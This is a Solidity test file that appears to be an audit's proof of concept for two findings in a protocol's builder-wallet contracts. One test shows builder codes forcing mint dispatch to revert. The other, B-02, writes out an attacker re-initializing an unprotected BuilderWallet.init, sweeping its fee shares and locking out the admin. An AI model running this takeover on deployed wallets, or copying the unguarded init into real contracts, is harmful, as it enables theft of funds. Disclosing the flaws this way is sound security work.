// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.24;
import "./BaseB.sol";
import {BuilderFactory, BuilderWallet} from "@contracts/RiskEngine.sol";
import {Errors} from "@libraries/Errors.sol";

contract BuilderB is BaseB {
    function setUp() public {
        _deploy();
        _fund(alice, 1e21);
        _fund(plp, 1e22);
    }

    /// sanity for the off-chain miner: same CREATE2 formula as RiskEngine._computeBuilderWallet with factory = address(0)
    function test_minerFormula() public pure {
        bytes32 ih = keccak256(abi.encodePacked(type(BuilderWallet).creationCode, abi.encode(address(0))));
        address a = address(uint160(uint256(keccak256(abi.encodePacked(bytes1(0xff), address(0), bytes32(0), ih)))));
        assertEq(a, 0x716071B5ea1D078314d6D9c1Af23a7D5a81C93D0);
    }

    /// claim B-01: any ordinary builder code makes dispatch revert (feeRecipient address forced into uint128)
    function test_B01_builderCode_reverts_dispatch() public {
        TokenId t = _leg(_base(), 0, 0, 0, 1000, 10);
        // the same wallet address is what RiskEngine.getFeeRecipient reports for the code
        address wallet = re.getFeeRecipient(0) ; // 0 -> address(0)
        assertEq(wallet, address(0));
        for (uint256 code = 1; code <= 5; ++code) {
            vm.expectRevert(Errors.CastingError.selector);
            _mint(alice, _list1(t), t, 1e18, code);
        }
        // also the plain view used by integrators reverts
        vm.expectRevert(Errors.CastingError.selector);
        pp.getRiskParameters(1);
        // without a builder code the very same mint works
        _mint(alice, _list1(t), t, 1e18, 0);
    }

    /// claim B-02: BuilderWallet.init has no access control; anyone can take over a deployed wallet and sweep its balance
    function test_B02_builderWallet_init_takeover() public {
        address protocolOwner = address(0x0123);
        address builderAdmin = address(0xB1D);
        address attacker = address(0xBAD);
        vm.prank(protocolOwner);
        BuilderFactory bf = new BuilderFactory(protocolOwner);
        vm.prank(protocolOwner);
        address wallet = bf.deployBuilder(42, builderAdmin);
        assertEq(BuilderWallet(wallet).builderAdmin(), builderAdmin);

        // the wallet accrues builder commission in the form of CollateralTracker shares.
        // (here delivered with a plain share transfer from an account with no positions)
        uint256 fees = ct0.balanceOf(plp) / 100;
        vm.prank(plp);
        ct0.transfer(wallet, fees);
        assertEq(ct0.balanceOf(wallet), fees);

        // attacker re-initializes and sweeps
        vm.startPrank(attacker);
        BuilderWallet(wallet).init(attacker);
        BuilderWallet(wallet).sweep(address(ct0), attacker);
        vm.stopPrank();
        assertEq(ct0.balanceOf(attacker), fees);
        assertEq(ct0.balanceOf(wallet), 0);
        // the real builder admin is locked out
        vm.prank(builderAdmin);
        vm.expectRevert(Errors.NotBuilder.selector);
        BuilderWallet(wallet).sweep(address(ct0), builderAdmin);
    }
}
